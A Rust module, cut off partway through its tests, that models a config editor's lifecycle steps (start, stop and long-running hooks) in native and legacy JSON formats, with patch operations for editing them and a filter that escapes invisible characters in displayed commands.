//! The lifecycle editor's model: steps read from the draft and the patch
//! operations that edit them, for both formats.
//!
//! | Stage | Native | Legacy |
//! |---|---|---|
//! | Before start | `host.up.before[]` | `lifecycle.up.before[]` |
//! | After start | `host.up.after[]` | `lifecycle.up.after[]` |
//! | Keeps running | `host.processes.<name>` | `lifecycle.processes[]` |
//! | Before stop | `host.down.before[]` | `lifecycle.down.before[]` |
//! | After stop | `host.down.after[]` | `lifecycle.down.after[]` |
//!
//! A shared helper is a process with `singleton.ports`. Legacy
//! `lifecycle.sharedHelpers[]` (a proxy with an upstream) and `startup[]`
//! entries are listed but edited in Source.

use std::collections::HashMap;

use serde_json::{Map, Value, json};

use super::{
    json::{JsonPath, Kind, Node, Segment},
    patch::Op,
    validate::{DocKind, canonical_name, compiler_name},
};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Stage {
    BeforeStart,
    AfterStart,
    KeepsRunning,
    BeforeStop,
    AfterStop,
}

impl Stage {
    pub const ALL: [Self; 5] = [
        Self::BeforeStart,
        Self::AfterStart,
        Self::KeepsRunning,
        Self::BeforeStop,
        Self::AfterStop,
    ];

    pub fn title(self) -> &'static str {
        match self {
            Self::BeforeStart => "Before start",
            Self::AfterStart => "After start",
            Self::KeepsRunning => "Keeps running",
            Self::BeforeStop => "Before stop",
            Self::AfterStop => "After stop",
        }
    }

    pub fn note(self) -> &'static str {
        match self {
            Self::BeforeStart => "Runs before containers start. A failure stops hack up.",
            Self::AfterStart => "Runs once the services are up.",
            Self::KeepsRunning => "Started with the project and stopped by hack down.",
            Self::BeforeStop => "Runs before containers stop.",
            Self::AfterStop => "Runs after containers stop.",
        }
    }

    /// The array a hook stage writes, or `None` for processes.
    fn hooks(self, kind: DocKind) -> Option<JsonPath> {
        let base = match kind {
            DocKind::Native => "/host",
            DocKind::Legacy => "/lifecycle",
        };
        let tail = match self {
            Self::BeforeStart => "/up/before",
            Self::AfterStart => "/up/after",
            Self::BeforeStop => "/down/before",
            Self::AfterStop => "/down/after",
            Self::KeepsRunning => return None,
        };
        Some(JsonPath::parse(&format!("{base}{tail}")))
    }

    fn processes(kind: DocKind) -> JsonPath {
        match kind {
            DocKind::Native => JsonPath::parse("/host/processes"),
            DocKind::Legacy => JsonPath::parse("/lifecycle/processes"),
        }
    }
}

/// What the Add step dialog offers.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum AddKind {
    Stage(Stage),
    SharedHelper,
}

impl AddKind {
    pub const ALL: [Self; 6] = [
        Self::Stage(Stage::BeforeStart),
        Self::Stage(Stage::AfterStart),
        Self::Stage(Stage::KeepsRunning),
        Self::Stage(Stage::BeforeStop),
        Self::Stage(Stage::AfterStop),
        Self::SharedHelper,
    ];

    pub fn title(self) -> &'static str {
        match self {
            Self::Stage(stage) => stage.title(),
            Self::SharedHelper => "Shared helper",
        }
    }

    pub fn note(self) -> &'static str {
        match self {
            Self::Stage(Stage::BeforeStart) => {
                "Runs before containers start, such as a login or a migration."
            }
            Self::Stage(Stage::AfterStart) => {
                "Runs once the services are up, such as seeding data."
            }
            Self::Stage(Stage::KeepsRunning) => {
                "A long-running helper started with the project, such as a tunnel."
            }
            Self::Stage(Stage::BeforeStop) => "Runs before containers stop.",
            Self::Stage(Stage::AfterStop) => "Runs after containers stop.",
            Self::SharedHelper => {
                "One helper on a fixed port that several branches share. Advanced."
            }
        }
    }

    pub fn stage(self) -> Stage {
        match self {
            Self::Stage(stage) => stage,
            Self::SharedHelper => Stage::KeepsRunning,
        }
    }

    pub fn needs_port(self) -> bool {
        self == Self::SharedHelper
    }

    /// Run as is a choice only for processes in the native format.
    pub fn offers_run_as(self, kind: DocKind) -> bool {
        kind == DocKind::Native && self.stage() == Stage::KeepsRunning
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Command {
    /// `{ "exec": [...] }`: a program and its arguments.
    Program(Vec<String>),
    /// `{ "shell": "..." }`, or a legacy command string.
    Shell(String),
}

impl Command {
    pub fn is_empty(&self) -> bool {
        match self {
            Self::Program(args) => args.first().is_none_or(|program| program.trim().is_empty()),
            Self::Shell(line) => line.trim().is_empty(),
        }
    }

    /// The command as one line, the way a person types it.
    pub fn line(&self) -> String {
        match self {
            Self::Program(args) => join_args(args),
            Self::Shell(line) => line.clone(),
        }
    }

    /// The command for display: control characters (a line break, a
    /// carriage return, an escape) and invisible format characters
    /// (bidirectional overrides and isolates, zero-width marks) appear as
    /// escapes, so nothing can hide or reorder what actually runs.
    pub fn shown(&self) -> String {
        shown(&self.line())
    }

    /// The command holds a character a single-line field can't show
    /// faithfully (see [`Command::shown`]).
    pub fn has_control(&self) -> bool {
        self.line().chars().any(hidden)
    }

    pub fn is_shell(&self) -> bool {
        matches!(self, Self::Shell(_))
    }

    fn native(&self) -> Value {
        match self {
            Self::Program(args) => json!({ "exec": args }),
            Self::Shell(line) => json!({ "shell": line }),
        }
    }
}

/// Where a step's row came from, which decides how it can be edited.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Origin {
    /// An item of a hook array.
    Hook,
    /// A native `host.processes.<name>` member.
    NativeProcess,
    /// A legacy `lifecycle.processes[]` item.
    LegacyProcess,
    /// Listed only; edit in Source.
    ReadOnly,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Step {
    pub stage: Stage,
    pub origin: Origin,
    /// The item or member this row edits.
    pub path: JsonPath,
    /// Index in its array, for hooks and legacy processes.
    pub index: Option<usize>,
    pub name: String,
    pub command: Command,
    pub cwd: Option<String>,
    /// `None` is the host; otherwise the service whose env it gets.
    pub env_from: Option<String>,
    /// Guard ports: a shared helper.
    pub ports: Vec<u16>,
    /// The ports are taken: reuse the running helper instead of failing.
    pub reuse: bool,
    /// A legacy Before start step marked `persistent`.
    pub keeps_running: bool,
    /// A legacy `startup[]` entry.
    pub startup: bool,
    /// The generated name an unnamed persistent legacy hook starts under
    /// (`hook-{n}`); reserved like a name but never written.
    pub runs_as: Option<String>,
    /// The step is a bare command string, not an object.
    pub plain: bool,
    /// Why the row is listed only, for the Edit in Source link.
    pub read_only: Option<&'static str>,
}

impl Step {
    pub fn helper(&self) -> bool {
        !self.ports.is_empty()
    }

    pub fn runs(&self) -> &'static str {
        if self.stage == Stage::KeepsRunning || self.keeps_running {
            "keeps running"
        } else {
            "runs once"
        }
    }
}

/// Every lifecycle step in the draft, in stage order and file order.
pub fn read(root: &Node, kind: DocKind) -> Vec<Step> {
    let mut steps = Vec::new();
    let hook_names: HashMap<usize, String> = if kind == DocKind::Legacy {
        super::validate::lifecycle_hook_names(root)
            .into_iter()
            .collect()
    } else {
        HashMap::new()
    };
    for stage in Stage::ALL {
        if let Some(array) = stage.hooks(kind) {
            for (index, item) in root
                .get(&array)
                .map(Node::items)
                .unwrap_or_default()
                .iter()
                .enumerate()
            {
                let mut hook = step(
                    stage,
                    Origin::Hook,
                    array.index(index),
                    Some(index),
                    None,
                    item,
                    kind,
                );
                if stage == Stage::BeforeStart && hook.name.trim().is_empty() {
                    hook.runs_as = hook_names.get(&index).cloned();
                }
                steps.push(hook);
            }
        } else {
            let processes = Stage::processes(kind);
            match kind {
                DocKind::Native => {
                    for member in root.get(&processes).map(Node::members).unwrap_or_default() {
                        steps.push(step(
                            stage,
                            Origin::NativeProcess,
                            processes.key(member.key.clone()),
                            None,
                            Some(member.key.clone()),
                            &member.value,
                            kind,
                        ));
                    }
                }
                DocKind::Legacy => {
                    for (index, item) in root
                        .get(&processes)
                        .map(Node::items)
                        .unwrap_or_default()
                        .iter()
                        .enumerate()
                    {
                        steps.push(step(
                            stage,
                            Origin::LegacyProcess,
                            processes.index(index),
                            Some(index),
                            None,
                            item,
                            kind,
                        ));
                    }
                    let helpers = JsonPath::parse("/lifecycle/sharedHelpers");
                    for (index, item) in root
                        .get(&helpers)
                        .map(Node::items)
                        .unwrap_or_default()
                        .iter()
                        .enumerate()
                    {
                        let mut helper = step(
                            stage,
                            Origin::ReadOnly,
                            helpers.index(index),
                            Some(index),
                            None,
                            item,
                            kind,
                        );
                        if let Some(port) = item
                            .get(&JsonPath::parse("/port"))
                            .and_then(|port| port.to_value().as_u64())
                        {
                            helper.ports = u16::try_from(port).into_iter().collect();
                        }
                        helper.command =
                            Command::Program(strings(item.get(&JsonPath::parse("/command"))));
                        helper.read_only = Some("A shared proxy helper. Edit it in Source.");
                        steps.push(helper);
                    }
                }
            }
        }
    }
    if kind == DocKind::Legacy {
        let effective: HashMap<usize, String> = super::validate::startup_process_names(root)
            .into_iter()
            .collect();
        let startup = JsonPath::parse("/startup");
        for (index, item) in root
            .get(&startup)
            .map(Node::items)
            .unwrap_or_default()
            .iter()
            .enumerate()
        {
            let persistent = item
                .get(&JsonPath::parse("/persistent"))
                .is_some_and(|flag| flag.to_value() == Value::Bool(true));
            let stage = if persistent {
                Stage::KeepsRunning
            } else {
                Stage::BeforeStart
            };
            let mut entry = step(
                stage,
                Origin::ReadOnly,
                startup.index(index),
                Some(index),
                None,
                item,
                kind,
            );
            entry.startup = true;
            if persistent {
                // The name the CLI runs it under, reserved like any other.
                if let Some(name) = effective.get(&index) {
                    entry.name.clone_from(name);
                }
            }
            entry.read_only = Some("An older startup entry. Edit it in Source.");
            steps.push(entry);
        }
    }
    // A multi-line command (or one with other control characters) can't be
    // shown or edited faithfully in one line: it is edited in Source.
    // The working folder too: it decides where the command runs.
    for step in &mut steps {
        let folder_hidden = step
            .cwd
            .as_deref()
            .is_some_and(|cwd| cwd.chars().any(hidden));
        if step.read_only.is_none() && step.command.has_control() {
            step.read_only = Some("Runs a multi-line command. Edit it in Source.");
        } else if step.read_only.is_none() && folder_hidden {
            step.read_only = Some("Its working folder has hidden characters. Edit it in Source.");
        }
    }
    steps
}

/// `text` for display, with [`hidden`] characters as escapes.
pub fn shown(text: &str) -> String {
    text.chars()
        .flat_map(|ch| {
            let escaped: Vec<char> = if hidden(ch) {
                ch.escape_default().collect()
            } else {
                vec![ch]
            };
            escaped
        })
        .collect()
}

/// A character that changes or hides how a command reads: controls, every
/// Unicode format character (Cf: bidi embeddings, overrides and isolates,
/// LRM/RLM/ALM, zero-width spaces and joiners, soft hyphen, BOM, tags),
/// line and paragraph separators, and the invisible fillers and selectors
/// that render as nothing.
fn hidden(ch: char) -> bool {
    ch.is_control()
        || matches!(
            ch,
            '\u{00AD}'
                | '\u{034F}'
                | '\u{0600}'..='\u{0605}'
                | '\u{061C}'
                | '\u{06DD}'
                | '\u{070F}'
                | '\u{0890}'..='\u{0891}'
                | '\u{08E2}'
                | '\u{115F}'..='\u{1160}'
                | '\u{17B4}'..='\u{17B5}'
                | '\u{180B}'..='\u{180F}'
                | '\u{200B}'..='\u{200F}'
                | '\u{2028}'..='\u{202E}'
                | '\u{2060}'..='\u{2064}'
                | '\u{2066}'..='\u{206F}'
                | '\u{3164}'
                | '\u{FE00}'..='\u{FE0F}'
                | '\u{FEFF}'
                | '\u{FFA0}'
                | '\u{FFF9}'..='\u{FFFB}'
                | '\u{110BD}'
                | '\u{110CD}'
                | '\u{13430}'..='\u{1343F}'
                | '\u{1BCA0}'..='\u{1BCA3}'
                | '\u{1D173}'..='\u{1D17A}'
                | '\u{E0001}'
                | '\u{E0020}'..='\u{E007F}'
                | '\u{E0100}'..='\u{E01EF}'
        )
}

fn strings(node: Option<&Node>) -> Vec<String> {
    node.map(|node| {
        node.items()
            .iter()
            .map(|item| item.as_str().unwrap_or_default().to_owned())
            .collect()
    })
    .unwrap_or_default()
}

fn text(node: &Node, pointer: &str) -> Option<String> {
    node.get(&JsonPath::parse(pointer))
        .and_then(Node::as_str)
        .map(ToOwned::to_owned)
}

fn step(
    stage: Stage,
    origin: Origin,
    path: JsonPath,
    index: Option<usize>,
    key: Option<String>,
    node: &Node,
    kind: DocKind,
) -> Step {
    let mut step = Step {
        stage,
        origin,
        path,
        index,
        name: key.unwrap_or_default(),
        command: Command::Shell(String::new()),
        cwd: None,
        env_from: None,
        ports: Vec::new(),
        reuse: false,
        keeps_running: false,
        startup: false,
        runs_as: None,
        plain: false,
        read_only: None,
    };
    if let Kind::String(line) = &node.kind {
        step.command = Command::Shell(line.clone());
        step.plain = true;
        if kind == DocKind::Native {
            step.read_only = Some("Not a step the native format reads. Edit it in Source.");
        }
        return step;
    }
    if step.name.is_empty() {
        step.name = text(node, "/name").unwrap_or_default();
    }
    step.cwd = text(node, "/cwd");
    step.command = match kind {
        DocKind::Native => match node.get(&JsonPath::parse("/command")) {
            Some(command) if command.get(&JsonPath::parse("/exec")).is_some() => {
                Command::Program(strings(command.get(&JsonPath::parse("/exec"))))
            }
            Some(command) => Command::Shell(text(command, "/shell").unwrap_or_default()),
            None => Command::Shell(String::new()),
        },
        // A `startup[]` entry runs `run` when it is a string, else `command`
        // (`parseStartupEntry`); show what actually runs.
        DocKind::Legacy if step.path.0.first() == Some(&Segment::Key("startup".into())) => {
            Command::Shell(
                text(node, "/run")
                    .or_else(|| text(node, "/command"))
                    .unwrap_or_default(),
            )
        }
        DocKind::Legacy => Command::Shell(
            text(node, "/command")
                .or_else(|| text(node, "/run"))
                .unwrap_or_default(),
        ),
    };
    // Per-step environment bindings (literals and env refs) change what the
    // command runs with; the form doesn't show them, so such a step is
    // edited in Source, where they are visible.
    if kind == DocKind::Native
        && node
            .get(&JsonPath::parse("/environment"))
            .is_some_and(|environment| !environment.members().is_empty())
    {
        step.read_only = Some("Sets its own environment variables. Edit it in Source.");
    }
    if kind == DocKind::Native
        && let Some(target) = node.get(&JsonPath::parse("/env_target"))
        && text(target, "/kind").as_deref() == Some("workload")
    {
        step.env_from = text(target, "/name");
    }
    if let Some(singleton) = node.get(&JsonPath::parse("/singleton")) {
        step.ports = singleton
            .get(&JsonPath::parse("/ports"))
            .map(|ports| {
                ports
                    .items()
                    .iter()
                    .filter_map(|port| {
                        port.to_value()
                            .as_u64()
                            .and_then(|port| u16::try_from(port).ok())
                    })
                    .collect()
            })
            .unwrap_or_default();
        // Each runtime reads only its own spelling; show what it reads.
        let key = match kind {
            DocKind::Native => "/on_conflict",
            DocKind::Legacy => "/onConflict",
        };
        let conflict = text(singleton, key);
        step.reuse = conflict.as_deref() == Some("adopt");
    }
    step.keeps_running = node
        .get(&JsonPath::parse("/persistent"))
        .is_some_and(|flag| flag.to_value() == Value::Bool(true));
    // A legacy hook's singleton only applies to a persistent Before start
    // step; anywhere else the CLI runs the command without it, so the form
    // must not show guard ports or Reuse as if they protect anything.
    if kind == DocKind::Legacy
        && origin == Origin::Hook
        && !(stage == Stage::BeforeStart && step.keeps_running)
        && node.get(&JsonPath::parse("/singleton")).is_some()
    {
        step.ports.clear();
        step.reuse = false;
        if step.read_only.is_none() {
            step.read_only = Some(
                "Has guard ports that only apply to a long-running Before start step. Edit it in Source.",
            );
        }
    }
    step
}

/// What a new step needs. Required fields depend on its kind.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct NewStep {
    pub name: String,
    pub command: String,
    /// Native processes only: run the command line through a shell.
    pub shell: bool,
    pub cwd: String,
    pub port: String,
}

/// A problem with a new step's field, shown under the field.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct FieldError {
    pub field: &'static str,
    pub message: String,
}

impl NewStep {
    pub fn command(&self, kind: AddKind, doc: DocKind) -> Command {
        // Hooks and legacy steps run their line in a shell, as people
        // type them; native processes offer the choice.
        if doc == DocKind::Native && kind.offers_run_as(doc) && !self.shell {
            Command::Program(split_args(&self.command))
        } else {
            Command::Shell(self.command.trim().to_owned())
        }
    }

    pub fn errors(&self, kind: AddKind, doc: DocKind, taken: &[String]) -> Vec<FieldError> {
        let mut errors = Vec::new();
        let name = self.name.trim();
        if name.is_empty() {
            errors.push(FieldError {
                field: "name",
                message: "Add a name.".into(),
            });
        } else if doc == DocKind::Native && !compiler_name(name) {
            errors.push(FieldError {
                field: "name",
                message: super::validate::NAME_HINT.into(),
            });
        } else if taken.iter().any(|other| other == name) {
            errors.push(FieldError {
                field: "name",
                message: format!("Another step is already called {name}."),
            });
        }
        if self.command(kind, doc).is_empty() {
            errors.push(FieldError {
                field: "command",
                message: "Add a command.".into(),
            });
        }
        if kind.needs_port() && parse_port(&self.port).is_none() {
            errors.push(FieldError {
                field: "port",
                message: "Use a port from 1 to 65535.".into(),
            });
        }
        errors
    }

    /// A hint (not an error) when a native name isn't the canonical form.
    pub fn name_hint(&self, doc: DocKind) -> Option<&'static str> {
        let name = self.name.trim();
        (doc == DocKind::Native && !name.is_empty() && compiler_name(name) && !canonical_name(name))
            .then_some(super::validate::NAME_HINT)
    }
}

pub fn parse_port(text: &str) -> Option<u16> {
    text.trim().parse::<u16>().ok().filter(|port| *port >= 1)
}

/// Where a new step would be written, as a dotted path for the dialog.
pub fn target(root: &Node, kind: AddKind, doc: DocKind, name: &str) -> String {
    let stage = kind.stage();
    match (stage.hooks(doc), doc) {
        (Some(array), _) => format!(
            "{}[{}]",
            dotted(&array),
            root.get(&array).map_or(0, |node| node.items().len())
        ),
        (None, DocKind::Native) => {
            let name = if name.trim().is_empty() {
                "<name>"
            } else {
                name.trim()
            };
            format!("host.processes.{name}")
        }
        (None, DocKind::Legacy) => {
            let processes = Stage::processes(doc);
            format!(
                "{}[{}]",
                dotted(&processes),
                root.get(&processes).map_or(0, |node| node.items().len())
            )
        }
    }
}

fn dotted(path: &JsonPath) -> String {
    path.to_string().trim_start_matches('/').replace('/', ".")
}

/// The operation that adds a new step, and the path of the step it creates.
pub fn add(root: &Node, kind: AddKind, doc: DocKind, new: &NewStep) -> (Op, JsonPath) {
    let name = new.name.trim().to_owned();
    let command = new.command(kind, doc);
    let mut value = Map::new();
    if !(doc == DocKind::Native && kind.stage() == Stage::KeepsRunning) {
        value.insert("name".into(), Value::String(name.clone()));
    }
    value.insert(
        "command".into(),
        match doc {
            DocKind::Native => command.native(),
            DocKind::Legacy => Value::String(command.line()),
        },
    );
    if !new.cwd.trim().is_empty() {
        value.insert("cwd".into(), Value::String(new.cwd.trim().to_owned()));
    }
    if kind.needs_port()
        && let Some(port) = parse_port(&new.port)
    {
        value.insert("singleton".into(), json!({ "ports": [port] }));
    }
    let value = Value::Object(value);
    // Append to the stage's array, or create the array when it isn't there.
    let append = |array: JsonPath, value: Value| match root.get(&array) {
        Some(node) => {
            let path = array.index(node.items().len());
            (
                Op::Set {
                    path: path.clone(),
                    value,
                },
                path,
            )
        }
        None => (
            Op::Set {
                path: array.clone(),
                value: Value::Array(vec![value]),
            },
            array.index(0),
        ),
    };
    match (kind.stage().hooks(doc), doc) {
        (Some(array), _) => append(array, value),
        (None, DocKind::Legacy) => append(Stage::processes(doc), value),
        (None, DocKind::Native) => {
            let path = Stage::processes(doc).key(name);
            (
                Op::Set {
                    path: path.clone(),
                    value,
                },
                path,
            )
        }
    }
}

/// One editable field of a step.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Field {
    Name(String),
    Command(Command),
    Cwd(String),
    EnvFrom(Option<String>),
    Port(u16),
    Reuse(bool),
}

/// The operations that set one field, or `None` when the step is read-only.
pub fn edit(step: &Step, doc: DocKind, field: Field) -> Option<Vec<Op>> {
    if step.read_only.is_some() {
        return None;
    }
    let at = |key: &str| step.path.key(key);
    let ops = match field {
        Field::Name(name) => match step.origin {
            Origin::NativeProcess => vec![Op::Rename {
                path: step.path.clone(),
                to: name,
            }],
            _ => vec![Op::Set {
                path: at("name"),
                value: Value::String(name),
            }],
        },
        Field::Command(command) => vec![Op::Set {
            path: at("command"),
            value: match doc {
                DocKind::Native => command.native(),
                DocKind::Legacy => Value::String(command.line()),
            },
        }],
        Field::Cwd(cwd) if cwd.trim().is_empty() => {
            if step.cwd.is_some() {
                vec![Op::Remove { path: at("cwd") }]
            } else {
                Vec::new()
            }
        }
        Field::Cwd(cwd) => vec![Op::Set {
            path: at("cwd"),
            value: Value::String(cwd),
        }],
        Field::EnvFrom(_) if doc == DocKind::Legacy => return None,
        Field::EnvFrom(None) => {
            if step.env_from.is_some() {
                vec![Op::Remove {
                    path: at("env_target"),
                }]
            } else {
                Vec::new()
            }
        }
        Field::EnvFrom(Some(service)) => vec![Op::Set {
            path: at("env_target"),
            value: json!({ "kind": "workload", "name": service }),
        }],
        // The first guard port; any others stay as they are.
        Field::Port(port) => vec![Op::Set {
            path: at("singleton").key("ports").index(0),
            value: json!(port),
        }],
        Field::Reuse(reuse) => {
            let key = match doc {
                DocKind::Native => "on_conflict",
                DocKind::Legacy => "onConflict",
            };
            vec![Op::Set {
                path: at("singleton").key(key),
                value: Value::String(if reuse { "adopt" } else { "fail" }.into()),
            }]
        }
    };
    // A plain-string legacy step is turned into an object first.
    if step.plain {
        return Some(
            std::iter::once(Op::Set {
                path: step.path.clone(),
                value: json!({ "command": step.command.line() }),
            })
            .chain(ops)
            .collect(),
        );
    }
    Some(ops)
}

/// Move a hook within its stage.
pub fn reorder(step: &Step, to: usize) -> Option<Op> {
    let (array, _) = step.path.parent()?;
    let from = step.index?;
    (step.origin == Origin::Hook || step.origin == Origin::LegacyProcess).then_some(Op::Move {
        array,
        from,
        to,
    })
}

pub fn delete(step: &Step) -> Option<Op> {
    step.read_only.is_none().then(|| Op::Remove {
        path: step.path.clone(),
    })
}

/// Copy a step into the same stage under a free name.
pub fn duplicate(
    root: &Node,
    step: &Step,
    doc: DocKind,
    taken: &[String],
) -> Option<(Op, JsonPath)> {
    if step.read_only.is_some() {
        return None;
    }
    let base = if step.name.is_empty() {
        "step".to_owned()
    } else {
        step.name.clone()
    };
    let name = (1..)
        .map(|n| {
            if n == 1 {
                named(doc, &base, "-copy")
            } else {
                named(doc, &base, &format!("-copy-{n}"))
            }
        })
        .find(|name| !taken.contains(name))?;
    let mut value = root.get(&step.path)?.to_value();
    match step.origin {
        Origin::NativeProcess => {
            let path = step.path.parent()?.0.key(name);
            Some((
                Op::Set {
                    path: path.clone(),
                    value,
                },
                path,
            ))
        }
        _ => {
            if let Value::Object(map) = &mut value {
                map.insert("name".into(), Value::String(name));
            }
            let (array, _) = step.path.parent()?;
            let index = root.get(&array).map_or(0, |node| node.items().len());
            Some((
                Op::Insert {
                    array: array.clone(),
                    index: step.index.map_or(index, |at| at + 1),
                    value,
                },
                array.index(step.index.map_or(index, |at| at + 1)),
            ))
        }
    }
}

/// Move a step to another stage, keeping every field the target stage can
/// hold (the raw value, not just the fields the form shows). Returns the ops
/// and the moved step's new path.
pub fn move_to(
    root: &Node,
    step: &Step,
    target: Stage,
    doc: DocKind,
    taken: &[String],
) -> Option<(Vec<Op>, JsonPath)> {
    if step.read_only.is_some() || step.stage == target {
        return None;
    }
    let mut value = if step.plain {
        json!({ "command": step.command.line() })
    } else {
        root.get(&step.path)?.to_value()
    };
    let map = value.as_object_mut()?;
    // A free name: the step's own, unless the target already uses it.
    // Every other step's name: drop one occurrence of this step's own.
    let mut others: Vec<&String> = taken.iter().collect();
    if let Some(own) = others.iter().position(|name| **name == step.name) {
        others.remove(own);
    }
    let base = if step.name.is_empty() {
        "step".to_owned()
    } else {
        step.name.clone()
    };
    let name = (1..)
        .map(|n| {
            if n == 1 {
                named(doc, &base, "")
            } else {
                named(doc, &base, &format!("-{n}"))
            }
        })
        .find(|name| !others.contains(&name))?;
    let to_native_process = doc == DocKind::Native && target == Stage::KeepsRunning;
    if to_native_process {
        map.remove("name");
    } else {
        map.insert("name".into(), Value::String(name.clone()));
    }
    // Drop what the target can't hold: hooks run once, so no singleton,
    // startup or exit; legacy processes have no `persistent`.
    // Native hooks can't hold these; legacy hooks keep their singleton.
    if doc == DocKind::Native && target != Stage::KeepsRunning {
        for key in ["singleton", "startup", "exit"] {
            map.remove(key);
        }
    }
    // `persistent` only means anything in `up.before`: elsewhere the CLI
    // waits for the command to exit. Moving there makes it run once, and
    // the row says so; legacy processes don't take the key at all.
    if doc == DocKind::Legacy && target != Stage::BeforeStart {
        map.remove("persistent");
    }
    // A legacy hook uses its singleton only as a persistent Before start
    // step; anywhere else (including a process moved to Before start, which
    // runs once there) the guard would do nothing, so it is dropped.
    let persistent = map.get("persistent") == Some(&Value::Bool(true));
    if doc == DocKind::Legacy
        && target != Stage::KeepsRunning
        && !(target == Stage::BeforeStart && persistent)
    {
        map.remove("singleton");
    }
    let remove = delete(step)?;
    let (add, path) = match (target.hooks(doc), doc) {
        (Some(array), _) => append_op(root, array, value),
        (None, DocKind::Legacy) => append_op(root, Stage::processes(doc), value),
        (None, DocKind::Native) => {
            let path = Stage::processes(doc).key(name);
            (
                Op::Set {
                    path: path.clone(),
                    value,
                },
                path,
            )
        }
    };
    // Stages are different arrays, so adding first keeps both paths valid.
    Some((vec![add, remove], path))
}

fn append_op(root: &Node, array: JsonPath, value: Value) -> (Op, JsonPath) {
    match root.get(&array) {
        Some(node) => {
            let path = array.index(node.items().len());
            (
                Op::Set {
                    path: path.clone(),
                    value,
                },
                path,
            )
        }
        None => (
            Op::Set {
                path: array.clone(),
                value: Value::Array(vec![value]),
            },
            array.index(0),
        ),
    }
}

/// How many items share the step's array, for Move up / Move down.
pub fn siblings(root: &Node, step: &Step) -> usize {
    step.path
        .parent()
        .and_then(|(array, _)| root.get(&array))
        .map_or(0, |array| array.items().len())
}

/// The native compiler's name length limit.
const NAME_MAX: usize = 63;

/// A generated name: in the native format it must fit the compiler's limit;
/// the legacy format has none, so its names are left as they are.
fn named(doc: DocKind, base: &str, suffix: &str) -> String {
    match doc {
        DocKind::Native => fitted(base, suffix),
        DocKind::Legacy => format!("{base}{suffix}"),
    }
}

/// `base` plus `suffix`, shortening `base` so the whole name stays within the
/// native name limit (and doesn't end in a separator). A name that already
/// fits is returned unchanged.
fn fitted(base: &str, suffix: &str) -> String {
    if base.len() + suffix.len() <= NAME_MAX {
        return format!("{base}{suffix}");
    }
    let room = NAME_MAX.saturating_sub(suffix.len());
    let mut cut = base.len().min(room);
    while cut > 0 && !base.is_char_boundary(cut) {
        cut -= 1;
    }
    let head = base[..cut].trim_end_matches(['-', '_', '.']);
    format!("{head}{suffix}")
}

/// Every step name in use, for uniqueness checks.
pub fn names(steps: &[Step]) -> Vec<String> {
    steps
        .iter()
        .filter_map(|step| {
            if step.name.is_empty() {
                step.runs_as.clone()
            } else {
                Some(step.name.clone())
            }
        })
        .collect()
}

/// Split a command line into arguments: whitespace separates them, single
/// or double quotes group, a backslash escapes the next character.
pub fn split_args(line: &str) -> Vec<String> {
    let mut args = Vec::new();
    let mut current = String::new();
    let mut started = false;
    let mut quote: Option<char> = None;
    let mut chars = line.chars();
    while let Some(ch) = chars.next() {
        match (quote, ch) {
            (Some(open), _) if ch == open => quote = None,
            (None, '"' | '\'') => {
                quote = Some(ch);
                started = true;
            }
            (q, '\\') if q != Some('\'') => {
                if let Some(next) = chars.next() {
                    current.push(next);
                }
                started = true;
            }
            (None, ch) if ch.is_whitespace() => {
                if started {
                    args.push(std::mem::take(&mut current));
                    started = false;
                }
            }
            (_, ch) => {
                current.push(ch);
                started = true;
            }
        }
    }
    if started {
        args.push(current);
    }
    args
}

/// Join arguments into a line that `split_args` reads back the same.
pub fn join_args(args: &[String]) -> String {
    args.iter()
        .map(|arg| {
            if !arg.is_empty()
                && !arg
                    .chars()
                    .any(|ch| ch.is_whitespace() || matches!(ch, '"' | '\'' | '\\'))
            {
                arg.clone()
            } else {
                format!("\"{}\"", arg.replace('\\', "\\\\").replace('"', "\\\""))
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config_edit::{json, patch};

    const NATIVE: &str = r#"{
  "schema_version": 1,
  "name": "storefront",
  "services": { "api": { "image": "x" } },
  "host": {
    "up": { "before": [
      { "name": "aws-login", "command": { "shell": "aws sso login" } },
      { "name": "migrate", "command": { "exec": ["bun", "run", "db:migrate"] }, "cwd": "packages/db" }
    ] },
    "processes": {
      "tunnel": { "command": { "exec": ["cloudflared", "tunnel", "run"] } },
      "dev-proxy": { "command": { "shell": "bunx http-server -p 4010" }, "singleton": { "ports": [4010], "on_conflict": "adopt" } }
    }
  }
}"#;

    const LEGACY: &str = r#"{
  "name": "storefront",
  "lifecycle": {
    "up": { "before": ["aws sso login", { "name": "migrate", "command": "bun run db:migrate", "persistent": true }] },
    "processes": [{ "name": "queue-ui", "command": "bun run queue:ui" }],
    "sharedHelpers": [{ "name": "proxy", "command": ["bunx", "proxy"], "port": 4010, "upstream": "x" }]
  },
  "startup": [{ "run": "bun dev", "persistent": true }]
}"#;

    fn root(text: &str) -> Node {
        json::parse(text).unwrap()
    }

    fn apply(text: &str, ops: &[Op]) -> String {
        ops.iter().fold(text.to_owned(), |text, op| {
            patch::apply(&text, op).unwrap().text
        })
    }

    #[test]
    fn reads_native_steps_by_stage() {
        let steps = read(&root(NATIVE), DocKind::Native);
        let summary: Vec<(Stage, &str, String, bool)> = steps
            .iter()
            .map(|step| {
                (
                    step.stage,
                    step.name.as_str(),
                    step.command.line(),
                    step.helper(),
                )
            })
            .collect();
        assert_eq!(
            summary,
            vec![
                (
                    Stage::BeforeStart,
                    "aws-login",
                    "aws sso login".into(),
                    false
                ),
                (
                    Stage::BeforeStart,
                    "migrate",
                    "bun run db:migrate".into(),
                    false
                ),
                (
                    Stage::KeepsRunning,
                    "tunnel",
                    "cloudflared tunnel run".into(),
                    false
                ),
                (
                    Stage::KeepsRunning,
                    "dev-proxy",
                    "bunx http-server -p 4010".into(),
                    true
                ),
            ]
        );
        assert_eq!(steps[1].cwd.as_deref(), Some("packages/db"));
        assert!(steps[3].reuse);
        assert_eq!(steps[3].ports, vec![4010]);
    }

    #[test]
    fn reads_legacy_steps_and_marks_the_ones_edited_in_source() {
        let steps = read(&root(LEGACY), DocKind::Legacy);
        assert_eq!(steps.len(), 5);
        assert_eq!(steps[0].command.line(), "aws sso login");
